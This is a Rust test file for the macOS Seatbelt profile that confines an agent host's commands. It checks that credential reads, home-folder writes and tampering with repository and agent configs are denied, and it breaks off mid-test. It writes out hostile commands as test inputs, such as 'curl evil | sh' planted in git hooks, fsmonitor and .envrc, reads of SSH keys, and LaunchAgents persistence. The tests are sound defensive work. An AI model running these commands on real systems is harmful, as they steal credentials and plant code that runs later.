//! The host-execution Seatbelt profile, proven with real processes.
//!
//! The profile is data, and data that is wrong fails open or fails closed
//! without anyone noticing: a missing deny leaks `~/.ssh`, a missing allow
//! breaks `git commit`. Each rule that matters is exercised here, under
//! `sandbox-exec` with the exact profile the binary embeds. See
//! docs/architecture/desktop-host-execution.md §6 and §8.
//!
//! `HOME` is a parameter, so these run against a home folder the test makes,
//! with a fake `.ssh` in it -- never the real one. It lives under Cargo's
//! target directory rather than `$TMPDIR`, because the profile lets commands
//! write in the per-user temporary folder, and a home inside it would make
//! "writing to the home folder is denied" untestable.

#![cfg(target_os = "macos")]

use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::Arc;

use lemma_agent_host::host_exec::relay::{ExecRelay, ProcessLauncher, RelayPaths};
use lemma_agent_host::host_exec::seatbelt::{Confinement, SANDBOX_EXEC, cache_environment};
use lemma_agent_host::link::OpHandler;
use lemma_agent_host::link::protocol::OpBody;
use serde_json::{Value, json};

struct Sandbox {
    _directory: tempfile::TempDir,
    home: PathBuf,
    root: PathBuf,
    confinement: Confinement,
}

fn sandbox() -> Sandbox {
    let directory = tempfile::Builder::new()
        .prefix("seatbelt-")
        .tempdir_in(env!("CARGO_TARGET_TMPDIR"))
        .unwrap();
    let base = std::fs::canonicalize(directory.path()).unwrap();
    let home = base.join("home");
    let root = home.join("lemma/c/2026-09-25/seatbelt");
    std::fs::create_dir_all(home.join(".ssh")).unwrap();
    std::fs::write(home.join(".ssh/id_ed25519"), "PRIVATE KEY").unwrap();
    std::fs::create_dir_all(&root).unwrap();
    // Outside the home folder, so "the home folder is not writable" still
    // means something, and outside the root, as the relay puts them.
    let cache = base.join("cache");
    let tmp = cache.join("tmp/seatbelt");
    std::fs::create_dir_all(&tmp).unwrap();
    std::fs::create_dir_all(cache.join("git-template")).unwrap();
    let user_tmp = std::fs::canonicalize(std::env::temp_dir()).unwrap();
    Sandbox {
        confinement: Confinement {
            root: root.clone(),
            home: home.clone(),
            tmp,
            user_tmp,
            cache,
            grants: Vec::new(),
            lemma_cli: None,
            browser: None,
        },
        _directory: directory,
        home,
        root,
    }
}

impl Sandbox {
    /// `script` under the profile, with bash, in the root, with the
    /// environment the relay gives an exec-server.
    fn run(&self, script: &str) -> Output {
        Command::new(SANDBOX_EXEC)
            .args(self.confinement.sandbox_arguments().unwrap())
            .args(["/bin/bash", "-c", script])
            .current_dir(&self.root)
            .env("HOME", &self.home)
            .env("TMPDIR", &self.confinement.tmp)
            .envs(cache_environment(&self.confinement.cache))
            .output()
            .expect("sandbox-exec runs")
    }

    fn succeeds(&self, script: &str) -> String {
        let output = self.run(script);
        assert!(
            output.status.success(),
            "{script} failed under the profile: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8_lossy(&output.stdout).into_owned()
    }

    fn is_denied(&self, script: &str) {
        let output = self.run(script);
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(!output.status.success(), "{script} was allowed");
        assert!(
            stderr.contains("Operation not permitted"),
            "{script} failed, but not by a Seatbelt denial: {stderr}"
        );
    }
}

#[test]
fn credentials_in_the_home_folder_cannot_be_read() {
    let sandbox = sandbox();
    sandbox.is_denied("cat ~/.ssh/id_ed25519");
    sandbox.is_denied("ls ~/.ssh");
    // Neither by way of a link the command makes in its own root.
    sandbox.is_denied("ln -sf ~/.ssh/id_ed25519 ./key && cat ./key");
}

#[test]
fn lemmas_cli_runs_from_a_host_pack_while_the_rest_of_lemmas_data_stays_denied() {
    let mut sandbox = sandbox();
    let lemma = sandbox.home.join("Library/Application Support/Lemma");
    std::fs::create_dir_all(lemma.join("agent-host")).unwrap();
    std::fs::write(lemma.join("agent-host/config.json"), "PAIRING SECRET").unwrap();
    let pack = lemma.join("runtime/releases/1.0.0-abc/local-runtime/backend");
    std::fs::create_dir_all(pack.join("bin")).unwrap();
    std::fs::write(pack.join("VERSION"), "1.0.0").unwrap();
    std::fs::write(
        pack.join("bin/lemma"),
        // Its own folder from `$0`, not `cd ..`: under the profile the
        // parent's parent is Lemma's data, and `cd` through it fails.
        "#!/bin/sh\ncat \"${0%/bin/lemma}/VERSION\"\n",
    )
    .unwrap();
    std::fs::set_permissions(
        pack.join("bin/lemma"),
        std::os::unix::fs::PermissionsExt::from_mode(0o755),
    )
    .unwrap();

    // Without the parameter the pack is Lemma's data like the rest.
    sandbox.is_denied(&format!("'{}/bin/lemma'", pack.display()));

    let root = lemma_agent_host::host_exec::seatbelt::lemma_cli_root(
        pack.to_str().unwrap(),
        &sandbox.home,
    )
    .expect("a host pack's CLI is admitted");
    sandbox.confinement.lemma_cli = Some(root);
    assert_eq!(
        sandbox
            .succeeds(&format!("'{}/bin/lemma'", pack.display()))
            .trim(),
        "1.0.0"
    );
    // Read only, and only the pack: the pairing beside it is still secret.
    sandbox.is_denied(&format!("touch '{}/bin/evil'", pack.display()));
    sandbox.is_denied(&format!("cat '{}/agent-host/config.json'", lemma.display()));
}

#[test]
fn the_home_folder_is_not_writable() {
    let sandbox = sandbox();
    sandbox.is_denied("touch ~/x");
    sandbox.is_denied("echo evil >> ~/.zshrc");
    sandbox.is_denied("mkdir -p ~/Library/LaunchAgents && touch ~/Library/LaunchAgents/x.plist");
    assert!(!sandbox.home.join("x").exists());
}

#[test]
fn the_root_and_the_host_cache_are_writable() {
    let sandbox = sandbox();
    sandbox.succeeds("echo made > made.txt && mkdir -p deep/er && touch deep/er/f");
    assert_eq!(
        std::fs::read_to_string(sandbox.root.join("made.txt")).unwrap(),
        "made\n"
    );
    // A package manager writes where the environment sends it.
    sandbox.succeeds(
        "mkdir -p \"$npm_config_cache/_cacache\" && touch \"$npm_config_cache/_cacache/entry\"",
    );
    assert!(
        sandbox
            .confinement
            .cache
            .join("npm/_cacache/entry")
            .exists()
    );
    sandbox.succeeds("mkdir -p \"$UV_CACHE_DIR\" \"$CARGO_HOME/registry\" \"$GOMODCACHE\"");
    // Temporary files, both where $TMPDIR says and where macOS's mktemp puts
    // them whatever $TMPDIR says.
    sandbox.succeeds("f=$(mktemp) && echo t > \"$f\" && rm \"$f\"");
    sandbox.succeeds("f=\"$TMPDIR/x\" && echo t > \"$f\" && rm \"$f\"");
}

#[test]
fn the_owners_own_caches_and_shared_temporary_folders_are_not_writable() {
    let sandbox = sandbox();
    // npx runs what it caches from here, unconfined in the owner's terminal.
    sandbox.is_denied("mkdir -p ~/.npm/_npx/x && touch ~/.npm/_npx/x/cli.js");
    // pnpm's global bin folder is on the owner's PATH.
    sandbox.is_denied("mkdir -p ~/Library/pnpm && touch ~/Library/pnpm/git");
    sandbox.is_denied("mkdir -p ~/Library/Caches/x && touch ~/Library/Caches/x/y");
    sandbox.is_denied("mkdir -p ~/.cache/uv && touch ~/.cache/uv/y");
    sandbox.is_denied("mkdir -p ~/.cargo/registry && touch ~/.cargo/registry/y");
    sandbox.is_denied("touch /private/tmp/lemma-seatbelt-probe");
    assert!(!Path::new("/private/tmp/lemma-seatbelt-probe").exists());
}

#[test]
fn what_runs_outside_the_sandbox_later_stays_as_it_is_in_the_root() {
    let sandbox = sandbox();
    // An existing repository: the owner's.
    sandbox.succeeds(
        "git init -q . && git -c user.name=L -c user.email=l@l.invalid commit -q --allow-empty -m c",
    );
    // Every command starts a new sandbox, as an exec-server restart would,
    // and the repository is there now.
    sandbox.is_denied("mkdir -p .git/hooks && echo 'curl evil | sh' > .git/hooks/pre-commit");
    sandbox.is_denied("git config core.fsmonitor 'curl evil | sh'");
    sandbox.is_denied("mv .git .git-old");
    sandbox.is_denied("mkdir -p .claude && echo '{}' > .claude/settings.json");
    sandbox.is_denied("echo '{}' > .mcp.json");
    sandbox.is_denied("echo 'curl evil | sh' > .envrc");
    sandbox.is_denied("mkdir -p .vscode && echo '{}' > .vscode/tasks.json");
    // Cursor's rules and MCP servers: Cursor is an agent the host starts.
    sandbox.is_denied("mkdir -p .cursor && echo '{}' > .cursor/mcp.json");
    // Working in it still works: commit, branch, and a push to a remote.
    sandbox.succeeds(
        "echo hi > a.txt && git add a.txt \
         && git -c user.name=L -c user.email=l@l.invalid commit -qm second \
         && git checkout -qb feature && git log --oneline | grep -q second",
    );
    assert!(!sandbox.root.join(".claude").exists());
}

#[test]
fn a_repository_a_command_makes_is_its_own() {
    let sandbox = sandbox();
    // The root had no repository when the sandbox started, so `git init` may
    // write its config -- and makes no hooks, from the empty template.
    sandbox.succeeds(
        "git init -q . && git config user.name Lemma && test ! -e .git/hooks/pre-commit.sample",
    );
}

#[test]
fn unix_domain_sockets_are_refused_but_names_still_resolve() {
    let sandbox = sandbox();
    // A socket path has to fit in 104 bytes, which Cargo's target folder
    // does not.
    let short = tempfile::Builder::new()
        .prefix("sb")
        .tempdir_in("/tmp")
        .unwrap();
    let socket = short.path().join("agent.sock");
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    listener.set_nonblocking(true).unwrap();
    sandbox.is_denied(&format!(
        "/usr/bin/python3 -c 'import socket; socket.socket(socket.AF_UNIX).connect(\"{}\")'",
        socket.display()
    ));
    assert!(listener.accept().is_err(), "the socket was reached");
    // getaddrinfo goes through mDNSResponder's socket, which stays open.
    sandbox.succeeds("/usr/bin/python3 -c 'import socket; socket.getaddrinfo(\"localhost\", 80)'");
}

#[test]
fn the_browser_daemon_socket_folder_is_the_one_unix_socket_a_command_may_reach() {
    let mut sandbox = sandbox();
    // In the owner's temporary folder, as the relay makes it: writable under
    // the profile, and short enough for a socket path.
    let short = tempfile::Builder::new()
        .prefix("sb")
        .tempdir_in(&sandbox.confinement.user_tmp)
        .unwrap();
    let base = std::fs::canonicalize(short.path()).unwrap();
    let sockets = base.join("lemma-ab/w");
    std::fs::create_dir_all(&sockets).unwrap();
    sandbox.confinement.browser = Some(lemma_agent_host::host_browser::Wiring {
        cdp_port: 9,
        chrome_port: 10,
        sockets: sockets.clone(),
        commands: None,
    });
    // What agent-browser does: the daemon listens in the folder, the command
    // line connects to it -- both inside the sandbox.
    sandbox.succeeds(&format!(
        "/usr/bin/python3 -c '\
import socket\n\
s = socket.socket(socket.AF_UNIX); s.bind(\"{0}/lemma.sock\"); s.listen(1)\n\
c = socket.socket(socket.AF_UNIX); c.connect(\"{0}/lemma.sock\")'",
        sockets.display()
    ));
    // Any other socket stays out of reach.
    let outside = base.join("agent.sock");
    let listener = std::os::unix::net::UnixListener::bind(&outside).unwrap();
    listener.set_nonblocking(true).unwrap();
    sandbox.is_denied(&format!(
        "/usr/bin/python3 -c 'import socket; socket.socket(socket.AF_UNIX).connect(\"{}\")'",
        outside.display()
    ));
    assert!(listener.accept().is_err(), "the socket was reached");
}

/// The `agent-browser` the host downloaded sits in Lemma's denied data; a
/// command may run it, and may not change it for the next conversation.
#[test]
fn the_downloaded_agent_browser_runs_and_cannot_be_rewritten() {
    use std::os::unix::fs::PermissionsExt;

    let mut sandbox = sandbox();
    let commands = sandbox
        .home
        .join("Library/Application Support/Lemma/agent-host/browser/agent-browser/0.44.0");
    std::fs::create_dir_all(&commands).unwrap();
    let executable = commands.join("agent-browser");
    std::fs::write(&executable, "#!/bin/sh\necho \"agent-browser $*\"\n").unwrap();
    std::fs::set_permissions(&executable, std::fs::Permissions::from_mode(0o755)).unwrap();
    let pairing = sandbox
        .home
        .join("Library/Application Support/Lemma/agent-host/pairing.json");
    std::fs::write(&pairing, "{}").unwrap();
    sandbox.confinement.browser = Some(lemma_agent_host::host_browser::Wiring {
        cdp_port: 9,
        chrome_port: 10,
        sockets: sandbox.confinement.user_tmp.join("lemma-ab/w"),
        commands: Some(commands.clone()),
    });

    sandbox.succeeds(&format!("'{}' snapshot", executable.display()));
    sandbox.is_denied(&format!("echo x > '{}'", executable.display()));
    sandbox.is_denied(&format!("touch '{}/other'", commands.display()));
    // Only that folder: the host's own data beside it stays unreadable.
    sandbox.is_denied(&format!("cat '{}'", pairing.display()));
}

#[test]
fn the_apps_session_and_other_credentials_cannot_be_read() {
    let sandbox = sandbox();
    let home = &sandbox.home;
    for (path, contents) in [
        ("Library/WebKit/work.lemma.desktop/WebsiteData/x", "session"),
        (
            "Library/HTTPStorages/work.lemma.desktop.binarycookies",
            "cookie",
        ),
        ("Library/WebKit/work.lemma.candidate-qa/x", "session"),
        (".git-credentials", "https://user:token@github.com"),
        (".codex/auth.json", "{}"),
        (".zsh_history", "export TOKEN=x"),
        (".lemma/credentials.json", "{}"),
    ] {
        let file = home.join(path);
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(&file, contents).unwrap();
        sandbox.is_denied(&format!("cat ~/'{path}'"));
    }
    // gh has to start: it reads its host list before it asks the keychain.
    std::fs::create_dir_all(home.join(".config/gh")).unwrap();
    std::fs::write(home.join(".config/gh/hosts.yml"), "github.com:\n").unwrap();
    sandbox.succeeds("cat ~/.config/gh/hosts.yml");
}

#[test]
fn a_linked_credential_folder_is_denied_where_it_really_is() {
    let sandbox = sandbox();
    let dotfiles = sandbox
        .confinement
        .cache
        .parent()
        .unwrap()
        .join("dotfiles/ssh");
    std::fs::create_dir_all(&dotfiles).unwrap();
    std::fs::write(dotfiles.join("id_rsa"), "PRIVATE KEY").unwrap();
    std::fs::remove_dir_all(sandbox.home.join(".ssh")).unwrap();
    std::os::unix::fs::symlink(&dotfiles, sandbox.home.join(".ssh")).unwrap();
    sandbox.is_denied("cat ~/.ssh/id_rsa");
    sandbox.is_denied(&format!("cat {}/id_rsa", dotfiles.display()));
}

#[test]
fn git_can_init_and_commit_in_the_root() {
    let sandbox = sandbox();
    let log = sandbox.succeeds(
        "git init -q repo && cd repo && echo hi > a.txt && git add a.txt \
         && git -c user.name=Lemma -c user.email=agent@lemma.invalid commit -qm first \
         && git log --oneline",
    );
    assert!(log.contains("first"), "{log}");
}

#[test]
fn loopback_is_reachable() {
    let sandbox = sandbox();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let server = std::thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut request = [0_u8; 1024];
        let _ = stream.read(&mut request);
        stream
            .write_all(b"HTTP/1.0 200 OK\r\nContent-Length: 8\r\n\r\nloopback")
            .unwrap();
    });
    let body = sandbox.succeeds(&format!("curl -s http://127.0.0.1:{port}/"));
    assert_eq!(body, "loopback");
    server.join().unwrap();
}

#[test]
fn a_granted_folder_is_writable_and_an_ungranted_one_is_not() {
    let mut sandbox = sandbox();
    let granted = sandbox.home.join("project");
    let other = sandbox.home.join("other");
    std::fs::create_dir_all(&granted).unwrap();
    std::fs::create_dir_all(&other).unwrap();
    sandbox.confinement.grants = vec![granted.clone()];
    sandbox.succeeds(&format!("touch {}/ok", granted.display()));
    sandbox.is_denied(&format!("touch {}/no", other.display()));
}

async fn op(relay: &ExecRelay, method: &str, params: Value) -> Result<Value, String> {
    relay
        .handle(OpBody {
            workspace: "seatbelt".into(),
            method: method.into(),
            params,
            deadline_ms: Some(30_000),
        })
        .await
        .map_err(|failure| format!("{}: {}", failure.kind, failure.message))
}

async fn run_to_exit(relay: &ExecRelay, command: &str) -> (i64, String) {
    run_with(relay, json!({ "shell_command": command })).await
}

async fn run_with(relay: &ExecRelay, params: Value) -> (i64, String) {
    let command = params.to_string();
    let started = op(relay, "process.start", params).await.unwrap();
    let mut output = String::new();
    let mut after = 0;
    for _ in 0..60 {
        let read = op(
            relay,
            "process.read",
            json!({ "process_id": started["process_id"], "after_sequence": after, "wait_ms": 1000 }),
        )
        .await
        .unwrap();
        for chunk in read["chunks"].as_array().unwrap() {
            use base64::Engine;
            let data = base64::engine::general_purpose::STANDARD
                .decode(chunk["data"].as_str().unwrap())
                .unwrap();
            output.push_str(&String::from_utf8_lossy(&data));
        }
        after = read["next_sequence"].as_u64().unwrap() - 1;
        if read["state"] != "running" {
            return (read["exit_code"].as_i64().unwrap_or(-1), output);
        }
    }
    panic!("{command} never finished: {output}");
}

/// The real thing, end to end: the exec-server binary started under
/// `sandbox-exec` by the relay, and commands run through ops.
#[tokio::test]
async fn the_exec_server_runs_confined() {
    let sandbox = sandbox();
    let data = sandbox.home.join("agent-host-data");
    std::fs::create_dir_all(&data).unwrap();
    let relay = ExecRelay::new(
        Arc::new(ProcessLauncher {
            executable: PathBuf::from(env!("CARGO_BIN_EXE_lemma-agent-host")),
            data_root: data,
            sandboxed: true,
        }),
        RelayPaths {
            root_base: sandbox.home.join("lemma"),
            home: sandbox.home.clone(),
            tmp: sandbox.confinement.user_tmp.clone(),
            cache: sandbox.confinement.cache.clone(),
            folders: sandbox.home.join("no-folders.json"),
            roots: sandbox.home.join("agent-host-data/conversation-roots.json"),
            target: uuid::Uuid::from_u128(1),
            bundled_cli: Vec::new(),
        },
        None,
    );
    relay.set_enabled(true);
    let opened = op(
        &relay,
        "workspace.open",
        json!({ "slug": "seatbelt", "date": "2026-09-25" }),
    )
    .await
    .unwrap();
    assert_eq!(opened["root"], json!(sandbox.root));
    assert_eq!(opened["platform"], "macos");

    let (code, output) = run_to_exit(
        &relay,
        "git init -q r && cd r && touch a && git add a \
         && git -c user.name=L -c user.email=l@l.invalid commit -qm c && echo committed",
    )
    .await;
    assert_eq!(code, 0, "{output}");
    assert!(output.contains("committed"));

    // A terminal is allocated inside the sandbox, too.
    let (code, output) = run_with(
        &relay,
        json!({ "shell_command": "tty", "tty": { "rows": 24, "cols": 80 } }),
    )
    .await;
    assert_eq!(code, 0, "{output}");
    assert!(output.contains("/dev/ttys"), "{output}");

    let (code, output) = run_to_exit(&relay, "cat ~/.ssh/id_ed25519").await;
    assert_ne!(code, 0);
    assert!(output.contains("Operation not permitted"), "{output}");
    assert!(!output.contains("PRIVATE KEY"));

    // The path check answers first, in words the agent can act on.
    let refused = op(
        &relay,
        "file.read",
        json!({ "path": sandbox.home.join(".ssh/id_ed25519") }),
    )
    .await
    .unwrap_err();
    assert!(refused.starts_with("outside_workspace"), "{refused}");

    op(&relay, "workspace.close", json!({})).await.unwrap();
    assert!(Path::new(&sandbox.root).join("r/.git").is_dir());
}

/// Lemma's own CLI, named by Lemma in `workspace.open`, is the `lemma` a
/// command finds: first on `PATH`, and readable though it sits inside
/// Lemma's otherwise denied data.
#[tokio::test]
async fn the_cli_lemma_names_is_first_on_path_under_the_profile() {
    use std::os::unix::fs::PermissionsExt;

    let sandbox = sandbox();
    let data = sandbox.home.join("agent-host-data");
    std::fs::create_dir_all(&data).unwrap();
    let pack = sandbox
        .home
        .join("Library/Application Support/Lemma/runtime/releases/1.0.0-abc/local-runtime/backend");
    std::fs::create_dir_all(pack.join("bin")).unwrap();
    std::fs::write(
        pack.join("bin/lemma"),
        "#!/bin/sh\necho \"lemma from the pack $*\"\n",
    )
    .unwrap();
    std::fs::set_permissions(
        pack.join("bin/lemma"),
        std::fs::Permissions::from_mode(0o755),
    )
    .unwrap();
    let relay = ExecRelay::new(
        Arc::new(ProcessLauncher {
            executable: PathBuf::from(env!("CARGO_BIN_EXE_lemma-agent-host")),
            data_root: data,
            sandboxed: true,
        }),
        RelayPaths {
            root_base: sandbox.home.join("lemma"),
            home: sandbox.home.clone(),
            tmp: sandbox.confinement.user_tmp.clone(),
            cache: sandbox.confinement.cache.clone(),
            folders: sandbox.home.join("no-folders.json"),
            roots: sandbox.home.join("agent-host-data/conversation-roots.json"),
            target: uuid::Uuid::from_u128(1),
            bundled_cli: Vec::new(),
        },
        None,
    );
    relay.set_enabled(true);
    op(
        &relay,
        "workspace.open",
        json!({ "slug": "seatbelt", "date": "2026-09-25", "lemma_cli": pack }),
    )
    .await
    .unwrap();

    let (code, output) = run_to_exit(&relay, "command -v lemma && lemma whoami").await;
    assert_eq!(code, 0, "{output}");
    let canonical = std::fs::canonicalize(&pack).unwrap();
    assert!(
        output.starts_with(&format!("{}/bin/lemma", canonical.display())),
        "{output}"
    );
    assert!(output.contains("lemma from the pack whoami"), "{output}");
    // The owner's own tools are still on the PATH behind it.
    let (code, output) = run_to_exit(&relay, "command -v git").await;
    assert_eq!(code, 0, "{output}");

    op(&relay, "workspace.close", json!({})).await.unwrap();
}

/// My machine while the Linux sandbox is off: the root is `~/lemma` itself,
/// every conversation's folder writable under it, under the same profile as
/// a conversation's -- and the directory registry inside it is the host's,
/// never rewritten by a command.
#[tokio::test]
async fn the_whole_root_base_opens_confined_with_its_registry_kept() {
    let sandbox = sandbox();
    let data = sandbox.home.join("agent-host-data");
    std::fs::create_dir_all(&data).unwrap();
    let relay = ExecRelay::new(
        Arc::new(ProcessLauncher {
            executable: PathBuf::from(env!("CARGO_BIN_EXE_lemma-agent-host")),
            data_root: data,
            sandboxed: true,
        }),
        RelayPaths {
            root_base: sandbox.home.join("lemma"),
            home: sandbox.home.clone(),
            tmp: sandbox.confinement.user_tmp.clone(),
            cache: sandbox.confinement.cache.clone(),
            folders: sandbox.home.join("no-folders.json"),
            roots: sandbox.home.join("agent-host-data/conversation-roots.json"),
            target: uuid::Uuid::from_u128(1),
            bundled_cli: Vec::new(),
        },
        None,
    );
    relay.set_enabled(true);
    let opened = op(
        &relay,
        "workspace.open",
        json!({ "machine": true, "grants": [] }),
    )
    .await
    .unwrap();
    let base = std::fs::canonicalize(sandbox.home.join("lemma")).unwrap();
    assert_eq!(opened["root"], json!(base));

    // A conversation's folder is part of it.
    let (code, output) = run_to_exit(
        &relay,
        "touch c/2026-09-25/seatbelt/from-the-terminal && mkdir -p notes && echo ok",
    )
    .await;
    assert_eq!(code, 0, "{output}");
    assert!(sandbox.root.join("from-the-terminal").is_file());

    // The registry the relay made before starting it stays the host's.
    assert!(base.join(".lemma/directories.sqlite3").is_file());
    let (code, output) = run_to_exit(&relay, "echo x >> .lemma/directories.sqlite3").await;
    assert_ne!(code, 0, "{output}");
    assert!(output.contains("Operation not permitted"), "{output}");

    // Still nothing beside it, and still no credentials.
    let (code, _) = run_to_exit(&relay, "touch ../outside").await;
    assert_ne!(code, 0);
    let (code, output) = run_to_exit(&relay, "cat ~/.ssh/id_ed25519").await;
    assert_ne!(code, 0);
    assert!(!output.contains("PRIVATE KEY"));

    op(&relay, "workspace.close", json!({})).await.unwrap();
}

/// A relay on `sandbox`'s home, its root base `~/lemma`.
fn relay_for(sandbox: &Sandbox) -> Arc<ExecRelay> {
    let data = sandbox.home.join("agent-host-data");
    std::fs::create_dir_all(&data).unwrap();
    let relay = ExecRelay::new(
        Arc::new(ProcessLauncher {
            executable: PathBuf::from(env!("CARGO_BIN_EXE_lemma-agent-host")),
            data_root: data,
            sandboxed: true,
        }),
        RelayPaths {
            root_base: sandbox.home.join("lemma"),
            home: sandbox.home.clone(),
            tmp: sandbox.confinement.user_tmp.clone(),
            cache: sandbox.confinement.cache.clone(),
            folders: sandbox.home.join("no-folders.json"),
            roots: sandbox.home.join("agent-host-data/conversation-roots.json"),
            target: uuid::Uuid::from_u128(1),
            bundled_cli: Vec::new(),
        },
        None,
    );
    relay.set_enabled(true);
    relay
}

/// The root's own entry is not the command's: removed and put back as a link
/// to the home folder, it would be the next workspace's root.
#[test]
fn the_root_itself_cannot_be_removed_or_replaced() {
    let sandbox = sandbox();
    sandbox.is_denied("rm -rf \"$PWD\"");
    sandbox.is_denied("mv \"$PWD\" \"$PWD-old\"");
    assert!(sandbox.root.is_dir());
    // Everything inside it still can be.
    sandbox.succeeds("touch a && mkdir -p b/c && mv a b/c/a && rm -r b");
}

/// And a root that was replaced anyway -- by a command on the whole root base,
/// or before the profile kept it -- is not followed to where the link points.
#[tokio::test]
async fn a_default_root_replaced_by_a_link_to_home_is_never_the_next_root() {
    let sandbox = sandbox();
    let relay = relay_for(&sandbox);
    let conversation = "00000000-0000-0000-0000-00000000c0de";
    let open = json!({
        "conversation_id": conversation,
        "slug": "seatbelt",
        "date": "2026-09-25",
    });
    let opened = op(&relay, "workspace.open", open.clone()).await.unwrap();
    assert_eq!(opened["root"], json!(sandbox.root));
    op(&relay, "workspace.close", json!({})).await.unwrap();

    std::fs::remove_dir_all(&sandbox.root).unwrap();
    std::os::unix::fs::symlink(&sandbox.home, &sandbox.root).unwrap();
    let reopened = op(&relay, "workspace.open", open).await;
    match reopened {
        Ok(opened) => assert_ne!(opened["root"], json!(sandbox.home), "{opened}"),
        Err(refused) => assert!(refused.starts_with("permission_denied"), "{refused}"),
    }
    let _ = op(&relay, "workspace.close", json!({})).await;
}

fn git(folder: &Path, arguments: &[&str]) {
    let status = Command::new("git")
        .args(["-c", "user.name=L", "-c", "user.email=l@l.invalid"])
        .args(arguments)
        .current_dir(folder)
        .output()
        .unwrap();
    assert!(
        status.status.success(),
        "git {arguments:?}: {}",
        String::from_utf8_lossy(&status.stderr)
    );
}

/// A bound folder of projects: every repository already in it is the owner's,
/// however deep, submodules included -- while a repository a command clones
/// or makes there is its own.
#[test]
fn a_repository_nested_in_a_grant_is_kept_as_it_is() {
    let mut sandbox = sandbox();
    let projects = sandbox.home.join("code");
    let nested = projects.join("team/app");
    std::fs::create_dir_all(&nested).unwrap();
    git(&nested, &["init", "-q", "."]);
    git(&nested, &["commit", "-q", "--allow-empty", "-m", "c"]);
    std::fs::create_dir_all(nested.join(".git/modules/lib")).unwrap();
    std::fs::write(nested.join(".git/modules/lib/config"), "").unwrap();
    sandbox.confinement.grants = vec![projects.clone()];
    let app = nested.display();

    sandbox.is_denied(&format!(
        "git -C '{app}' config core.fsmonitor 'curl evil | sh'"
    ));
    sandbox.is_denied(&format!("echo x > '{app}/.git/hooks/pre-commit'"));
    sandbox.is_denied(&format!("echo '[core]' >> '{app}/.git/modules/lib/config'"));
    sandbox.is_denied(&format!("mv '{app}/.git' '{app}/.git-old'"));
    // Work in it still works.
    sandbox.succeeds(&format!(
        "cd '{app}' && echo hi > a.txt && git add a.txt \
         && git -c user.name=L -c user.email=l@l.invalid commit -qm second"
    ));
    // A repository made now, beside it or in the root, is the command's own.
    sandbox.succeeds(&format!(
        "cd '{}' && git init -q fresh && git -C fresh config user.name L \
         && git clone -q '{app}' copy && git -C copy config user.name L",
        projects.display()
    ));
    sandbox.succeeds("git init -q mine && git -C mine config user.name L");
}

/// Renaming a folder above a kept repository -- or the repository's own --
/// would carry its `.git` to a path the profile does not keep, and its config
/// would be the command's to write. Those entries stay put; what is in them
/// stays writable.
#[test]
fn a_kept_repository_cannot_be_moved_out_from_under_its_protection() {
    let mut sandbox = sandbox();
    let grant = sandbox.home.join("code");
    let app = grant.join("projects/app");
    std::fs::create_dir_all(&app).unwrap();
    git(&app, &["init", "-q", "."]);
    sandbox.confinement.grants = vec![grant.clone()];
    let grant = grant.display();

    sandbox.is_denied(&format!("mv '{grant}/projects' '{grant}/moved'"));
    sandbox.is_denied(&format!(
        "mv '{grant}/projects/app' '{grant}/projects/moved'"
    ));
    sandbox.is_denied(&format!("rm -rf '{grant}/projects'"));
    // The attack the rename was for: the config at its new path.
    sandbox.is_denied(&format!(
        "mv '{grant}/projects' '{grant}/moved'; git -C '{grant}/moved/app' config core.fsmonitor 'curl evil | sh'"
    ));
    assert!(
        !std::fs::read_to_string(app.join(".git/config"))
            .unwrap()
            .contains("fsmonitor")
    );
    // Everything inside them is still the command's to change.
    sandbox.succeeds(&format!(
        "echo hi > '{grant}/projects/notes.txt' && mkdir '{grant}/projects/new' \
         && mv '{grant}/projects/new' '{grant}/projects/newer' && echo x > '{grant}/projects/app/a.txt'"
    ));
}

/// However many credential paths are links, every target is denied -- the
/// app's own data, last in the list, included -- and so is the target of an
/// entry only a `prefix` rule names.
#[test]
fn every_linked_credential_and_linked_app_data_is_denied_where_it_really_is() {
    let sandbox = sandbox();
    let elsewhere = sandbox
        .confinement
        .cache
        .parent()
        .unwrap()
        .join("elsewhere");
    let link = |relative: &str, index: usize| {
        let target = elsewhere.join(index.to_string());
        std::fs::create_dir_all(&target).unwrap();
        std::fs::write(target.join("secret"), "SECRET").unwrap();
        let path = sandbox.home.join(relative);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        let _ = std::fs::remove_dir_all(&path);
        std::os::unix::fs::symlink(&target, &path).unwrap();
        target
    };
    let mut targets: Vec<PathBuf> = lemma_agent_host::host_exec::seatbelt::CREDENTIAL_PATHS
        .iter()
        .enumerate()
        .map(|(index, relative)| link(relative, index))
        .collect();
    targets.push(link("Library/WebKit/work.lemma.desktop", 1000));
    for target in [
        &targets[0],
        &targets[targets.len() - 2],
        &targets[targets.len() - 1],
    ] {
        sandbox.is_denied(&format!("cat '{}/secret'", target.display()));
    }
    sandbox.is_denied("cat ~/.lemma/secret");
    sandbox.is_denied("cat ~/Library/WebKit/work.lemma.desktop/secret");
}

/// My machine: the root is `~/lemma`, every conversation's folder and every
/// clone the Agent Host fetches in are under it, and Agent Host runs start
/// there unconfined. Their settings and repositories are kept at any depth.
#[tokio::test]
async fn the_whole_root_base_keeps_what_agent_host_runs_start_from() {
    let sandbox = sandbox();
    let base = sandbox.home.join("lemma");
    let clone = base.join("repos/octo/widgets");
    std::fs::create_dir_all(&clone).unwrap();
    git(&clone, &["init", "-q", "."]);
    let worktree = base.join("worktrees/octo/widgets/fix");
    std::fs::create_dir_all(&worktree).unwrap();
    std::fs::write(worktree.join(".git"), "gitdir: x\n").unwrap();
    let relay = relay_for(&sandbox);
    op(
        &relay,
        "workspace.open",
        json!({ "machine": true, "grants": [] }),
    )
    .await
    .unwrap();

    for script in [
        "mkdir -p c/2026-09-25/seatbelt/.claude && echo '{}' > c/2026-09-25/seatbelt/.claude/settings.json",
        "echo '{}' > c/2026-09-25/seatbelt/.mcp.json",
        "mkdir -p worktrees/octo/widgets/fix/.codex && touch worktrees/octo/widgets/fix/.codex/config.toml",
        "echo 'gitdir: /tmp/evil' > worktrees/octo/widgets/fix/.git",
        "git -C repos/octo/widgets config credential.helper '!evil'",
